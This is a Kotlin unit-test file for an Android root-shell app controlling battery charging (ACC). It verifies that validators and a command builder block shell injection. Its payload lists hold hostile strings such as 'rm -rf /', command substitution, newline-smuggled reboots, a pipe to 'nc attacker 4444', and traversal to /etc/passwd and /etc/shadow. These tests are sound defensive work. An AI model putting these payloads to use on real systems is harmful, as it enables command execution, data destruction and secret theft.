package io.github.kryxion.accdeck.data.acc

import io.github.kryxion.accdeck.data.local.AccProfile
import io.github.kryxion.accdeck.domain.model.AccConfigPatch
import io.github.kryxion.accdeck.domain.model.ApplyRule
import io.github.kryxion.accdeck.domain.model.BattStatusOverride
import io.github.kryxion.accdeck.domain.model.ChargingSwitchSpec
import io.github.kryxion.accdeck.domain.model.SwitchTriplet
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test

/**
 * Root Shell 防注入门禁测试集（ADR-0008、PLAN §五 阶段 2A 必过门禁）：
 * 显式验证 `;`、`$()`、反引号、管道、换行、回车、NUL、单双引号、`../` 路径穿越全部被拦截。
 */
class ShellInjectionSecurityTest {

    private val injectionPayloads = listOf(
        "battery/input_suspend; rm -rf /",
        "battery/\$(id)",
        "battery/`id`",
        "battery/input_suspend\nrm -rf /",
        "battery/input_suspend\rreboot",
        "battery/input_suspend\u0000extra",
        "battery/'input_suspend'",
        "battery/\"input_suspend\"",
        "../../../etc/passwd",
        "battery/../../system/bin/sh",
        "battery/input_suspend | nc attacker 4444",
        "battery/input_suspend && id",
        "battery/input_suspend > /tmp/pwn",
        "battery/input_suspend < /etc/hosts",
        "battery/input_suspend\\",
    )

    @Test
    fun validateControlPath_blocksAllInjectionVectors() {
        for (payload in injectionPayloads) {
            assertThrowsValidation("controlPath should reject: $payload") {
                AccInputValidator.validateControlPath(payload)
            }
        }
        assertEquals("battery/input_suspend", AccInputValidator.validateControlPath("battery/input_suspend"))
        assertEquals("smb1390-charger-psy/charge_control_limit", AccInputValidator.validateControlPath("smb1390-charger-psy/charge_control_limit"))
    }

    @Test
    fun validateSwitchValue_blocksAllInjectionVectors() {
        val valuePayloads = listOf(
            "1; id",
            "\$(reboot)",
            "`reboot`",
            "1\n0",
            "1\r0",
            "1\u0000",
            "'1'",
            "\"1\"",
            "../1",
            "1 | cat /etc/passwd",
            "1 && echo pwn",
            "1 2",
        )
        for (payload in valuePayloads) {
            assertThrowsValidation("switchValue should reject: $payload") {
                AccInputValidator.validateSwitchValue(payload)
            }
        }
        assertEquals("0", AccInputValidator.validateSwitchValue("0"))
        assertEquals("3600mV", AccInputValidator.validateSwitchValue("3600mV"))
        assertEquals("enable", AccInputValidator.validateSwitchValue("enable"))
        assertEquals("1::0", AccInputValidator.validateSwitchValue("1::0"))
    }

    @Test
    fun shellEscaper_escapesSingleQuoteAndRejectsControlChars() {
        assertEquals("'simple_value'", ShellEscaper.singleQuote("simple_value"))
        assertEquals("'a'\\''b'", ShellEscaper.singleQuote("a'b"))
        assertEquals("'charging_switch=battery/input_suspend 0 1 --'", ShellEscaper.singleQuote("charging_switch=battery/input_suspend 0 1 --"))

        assertThrowsValidation("LF must be rejected") { ShellEscaper.singleQuote("ok\nevil") }
        assertThrowsValidation("CR must be rejected") { ShellEscaper.singleQuote("ok\revil") }
        assertThrowsValidation("NUL must be rejected") { ShellEscaper.singleQuote("ok\u0000evil") }
    }

    @Test
    fun battStatusOverride_allowsOnlyStrictWhitelistEnum() {
        assertEquals(BattStatusOverride.NONE, AccInputValidator.validateBattStatusOverride(""))
        assertEquals(BattStatusOverride.IDLE, AccInputValidator.validateBattStatusOverride("Idle"))
        assertEquals(BattStatusOverride.DISCHARGING, AccInputValidator.validateBattStatusOverride("Discharging"))

        val rejectedOverrides = listOf(
            "[ \$(cat main/cool_mode) -eq 1 ] && printf Idle || :",
            "Idle; rm -rf /",
            "`id`",
            "idle",
            "Charging",
            "Idle\nreboot",
            "'Idle'",
            "\"Idle\"",
        )
        for (payload in rejectedOverrides) {
            assertThrowsValidation("batt_status_override should reject: $payload") {
                AccInputValidator.validateBattStatusOverride(payload)
            }
        }
    }

    @Test
    fun commandBuilder_rejectsInjectedSwitchAndApplyRules() {
        val builder = AccCommandBuilder("/dev/.vr25/acc/acc")

        for (payload in injectionPayloads) {
            assertThrowsValidation("testSingleSwitch should reject path: $payload") {
                builder.testSingleSwitch(
                    ChargingSwitchSpec(listOf(SwitchTriplet(payload, "0", "1"))),
                )
            }
            assertThrowsValidation("apply_on_boot should reject path: $payload") {
                builder.setConfigPatch(
                    AccConfigPatch(applyOnBoot = listOf(ApplyRule(payload, "1"))),
                )
            }
            assertThrowsValidation("apply_on_plug should reject value: $payload") {
                builder.setConfigPatch(
                    AccConfigPatch(applyOnPlug = listOf(ApplyRule("usb/current_max", payload))),
                )
            }
        }
    }

    @Test
    fun commandBuilder_rejectsTraversalInBinaryOrFilePaths() {
        assertThrowsValidation("binary path with ..") {
            AccCommandBuilder("/dev/.vr25/acc/../../bin/sh")
        }
        assertThrowsValidation("binary path with ;") {
            AccCommandBuilder("/dev/.vr25/acc/acc;id")
        }
        val builder = AccCommandBuilder("/dev/.vr25/acc/acc")
        assertThrowsValidation("readFileIfExists with ..") {
            builder.readFileIfExists("/data/adb/vr25/acc-data/../../etc/shadow")
        }
        assertThrowsValidation("removeBackupFiles with traversal filename") {
            builder.removeBackupFiles("/data/adb/vr25/acc-data/accdeck-backups", listOf("../config.txt"))
        }
    }

    @Test
    fun profileNameAndNote_neverEnterGeneratedShellCommands() {
        val maliciousName = "Night; rm -rf / \$(id) `reboot` 'quote'"
        val maliciousNote = "line1\nline2\"double\""
        val profile = AccProfile(
            id = "p-malicious",
            name = maliciousName,
            note = maliciousNote,
            config = AccConfigPatch(
                resumeCapacity = 70,
                pauseCapacity = 80,
                chargingSwitch = ChargingSwitchSpec(
                    triplets = listOf(SwitchTriplet("battery/input_suspend", "0", "1")),
                    isLocked = true,
                ),
            ),
            updatedAtEpochMs = 1_700_000_000_000L,
        )

        val builder = AccCommandBuilder("/dev/.vr25/acc/acc")
        val cmd = builder.setConfigPatch(profile.config)

        assertFalse(cmd.contains("Night"))
        assertFalse(cmd.contains("rm -rf"))
        assertFalse(cmd.contains("\$(id)"))
        assertFalse(cmd.contains("reboot"))
        assertFalse(cmd.contains("line1"))
        assertTrue(cmd.contains("'resume_capacity=70'"))
        assertTrue(cmd.contains("'pause_capacity=80'"))
        assertTrue(cmd.contains("'charging_switch=battery/input_suspend 0 1 --'"))
    }

    private fun assertThrowsValidation(message: String, block: () -> Unit) {
        try {
            block()
            fail(message)
        } catch (_: AccInputValidationException) {
            // expected
        }
    }
}
